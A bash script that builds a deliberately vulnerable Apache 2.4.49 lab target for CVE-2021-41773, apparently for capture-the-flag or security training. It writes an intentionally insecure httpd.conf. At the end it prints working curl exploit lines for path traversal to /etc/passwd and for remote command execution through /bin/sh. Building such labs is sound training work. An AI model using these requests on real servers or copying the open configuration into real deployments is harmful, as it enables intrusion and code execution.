#!/usr/bin/env bash
# build-manual.sh - hand-run build of the apache-path-traversal target (CVE-2021-41773).
#
# For TESTING only. The Proxmox golden-template build is build.sh; this one is the same
# recipe applied directly inside a fresh Ubuntu VM so you can log in, poke at it, and
# confirm the exploit works before you commit to a golden template.
#
# This script, unlike build.sh, also:
#   - adds a sudo user so you can log in and troubleshoot,
#   - installs and enables openssh-server so you can reach it over the network.
#
# Run it on a FRESH VM you do not mind rebuilding. It installs packages, compiles Apache
# 2.4.49 under /opt/httpd, writes a vulnerable config, and opens port 80. Do not run it
# on a machine you care about and never expose port 80 of this VM to the internet.
#
#   sudo SUDO_LAB_USER=tester SUDO_LAB_PASS='something-strong' bash build-manual.sh
#
# Or let it prompt you for the password:
#
#   sudo bash build-manual.sh
#
# Environment variables (all optional):
#   SUDO_LAB_USER   username to create with sudo rights  (default: tester)
#   SUDO_LAB_PASS   password for that user               (default: prompted)
#   FLAG            value written to /var/www/flag.txt   (default: DW{manual-build-ok})
#
# License: GPL-3.0, Dire Wolf Security.

set -euo pipefail

SUDO_LAB_USER="${SUDO_LAB_USER:-tester}"
FLAG="${FLAG:-DW{manual-build-ok}}"
WORK="/var/tmp/apache-path-traversal-build"
TARBALL_SHA='345d3b9b218b1974d1cebd5ae72f6a661d83b52d839310222ff9ec94abb62205'
TARBALL_URL='https://archive.apache.org/dist/httpd/httpd-2.4.49.tar.gz'

say() { printf '\n== %s\n' "$*"; }
ok()  { printf '   ok: %s\n' "$*"; }
die() { printf '   ERROR: %s\n' "$*" >&2; exit 1; }

(( EUID == 0 )) || die "Run this as root (try: sudo bash $0)."
command -v apt-get >/dev/null || die "This script expects an apt-based Ubuntu/Debian VM."

if [[ -z "${SUDO_LAB_PASS:-}" ]]; then
    say "Set a password for sudo user '$SUDO_LAB_USER'"
    read -r -s -p "   password: " SUDO_LAB_PASS; echo
    read -r -s -p "   confirm : " confirm; echo
    [[ "$SUDO_LAB_PASS" == "$confirm" ]] || die "Passwords did not match."
    [[ -n "$SUDO_LAB_PASS" ]] || die "Empty password not allowed."
fi

mkdir -p "$WORK"

say "Install build and runtime packages"
export DEBIAN_FRONTEND=noninteractive
apt-get update
apt-get install -y \
    build-essential wget curl ca-certificates sudo \
    openssh-server \
    libpcre3-dev libapr1-dev libaprutil1-dev libexpat1-dev
ok "packages installed"

say "Enable sshd"
systemctl enable --now ssh
ok "ssh listening"

say "Create sudo user '$SUDO_LAB_USER'"
if id "$SUDO_LAB_USER" >/dev/null 2>&1; then
    ok "user already exists"
else
    useradd -m -s /bin/bash "$SUDO_LAB_USER"
fi
echo "${SUDO_LAB_USER}:${SUDO_LAB_PASS}" | chpasswd
usermod -aG sudo "$SUDO_LAB_USER"
ok "sudo rights granted"

say "Create unprivileged web user 'www-data' (if missing)"
id www-data >/dev/null 2>&1 || useradd -r -s /usr/sbin/nologin www-data
ok "www-data present"

say "Download Apache 2.4.49 source (pinned sha256)"
TARBALL="$WORK/httpd-2.4.49.tar.gz"
if [[ -f "$TARBALL" ]] && echo "$TARBALL_SHA  $TARBALL" | sha256sum -c --status; then
    ok "already have httpd-2.4.49.tar.gz"
else
    curl -fL --progress-bar -o "$TARBALL.part" "$TARBALL_URL"
    mv "$TARBALL.part" "$TARBALL"
    echo "$TARBALL_SHA  $TARBALL" | sha256sum -c --status \
        || die "checksum mismatch on httpd-2.4.49.tar.gz"
    ok "checksum matches"
fi

say "Compile and install Apache under /opt/httpd"
if [[ -x /opt/httpd/bin/apachectl ]]; then
    ok "already built (skipping compile; delete /opt/httpd to rebuild)"
else
    cd "$WORK"
    rm -rf httpd-2.4.49
    tar xzf httpd-2.4.49.tar.gz
    cd httpd-2.4.49
    ./configure --prefix=/opt/httpd \
        --enable-cgid --enable-cgi --enable-mpms-shared=all \
        --with-apr=/usr/bin/apr-1-config \
        --with-apr-util=/usr/bin/apu-1-config \
        >"$WORK/httpd-configure.log" 2>&1 \
        || { tail -40 "$WORK/httpd-configure.log"; die "configure failed (log above)"; }
    make -j"$(nproc)" >"$WORK/httpd-make.log" 2>&1 \
        || { tail -40 "$WORK/httpd-make.log"; die "make failed (log above)"; }
    make install >"$WORK/httpd-install.log" 2>&1 \
        || { tail -40 "$WORK/httpd-install.log"; die "make install failed (log above)"; }
    ok "apache installed under /opt/httpd"
fi

say "Write the vulnerable httpd.conf"
mkdir -p /opt/httpd/cgi-bin /opt/httpd/htdocs /opt/httpd/icons /opt/httpd/logs
echo 'It works.' > /opt/httpd/htdocs/index.html
cat > /opt/httpd/conf/httpd.conf <<'CONF'
ServerRoot "/opt/httpd"
Listen 80
LoadModule mpm_event_module modules/mod_mpm_event.so
LoadModule authz_core_module modules/mod_authz_core.so
LoadModule unixd_module modules/mod_unixd.so
LoadModule mime_module modules/mod_mime.so
LoadModule log_config_module modules/mod_log_config.so
LoadModule dir_module modules/mod_dir.so
LoadModule alias_module modules/mod_alias.so
LoadModule cgid_module modules/mod_cgid.so
User www-data
Group www-data
ServerName localhost
PidFile "/opt/httpd/logs/httpd.pid"
TypesConfig conf/mime.types
DocumentRoot "/opt/httpd/htdocs"
<Directory "/opt/httpd/htdocs">
    Require all granted
</Directory>
<Directory />
    AllowOverride none
    Require all granted
</Directory>
Alias /icons/ "/opt/httpd/icons/"
<Directory "/opt/httpd/icons">
    Require all granted
</Directory>
ScriptAlias /cgi-bin/ "/opt/httpd/cgi-bin/"
<Directory "/opt/httpd/cgi-bin">
    AllowOverride None
    Options None
    Require all granted
</Directory>
CONF
ok "httpd.conf written"

say "Write the flag at /var/www/flag.txt"
mkdir -p /var/www
printf '%s\n' "$FLAG" > /var/www/flag.txt
chown www-data:www-data /var/www/flag.txt
chmod 640 /var/www/flag.txt
ok "flag written"

say "Install and enable systemd unit for httpd"
cat > /etc/systemd/system/httpd.service <<'UNIT'
[Unit]
Description=Apache 2.4.49 (lab target, CVE-2021-41773)
After=network.target

[Service]
Type=forking
ExecStart=/opt/httpd/bin/apachectl start
ExecStop=/opt/httpd/bin/apachectl stop
PIDFile=/opt/httpd/logs/httpd.pid

[Install]
WantedBy=multi-user.target
UNIT
systemctl daemon-reload
systemctl enable --now httpd
ok "httpd running"

say "Done."
IP="$(hostname -I 2>/dev/null | awk '{print $1}')"
cat <<EOF

Test from another host:

  ssh ${SUDO_LAB_USER}@${IP:-<this-vm-ip>}
  curl -sI http://${IP:-<this-vm-ip>}/
  curl -s --path-as-is "http://${IP:-<this-vm-ip>}/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd"
  curl -s --path-as-is --data "echo Content-Type: text/plain; echo; cat /var/www/flag.txt" \\
      "http://${IP:-<this-vm-ip>}/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"

Logs from the build are in $WORK/*.log if anything looks wrong.
EOF
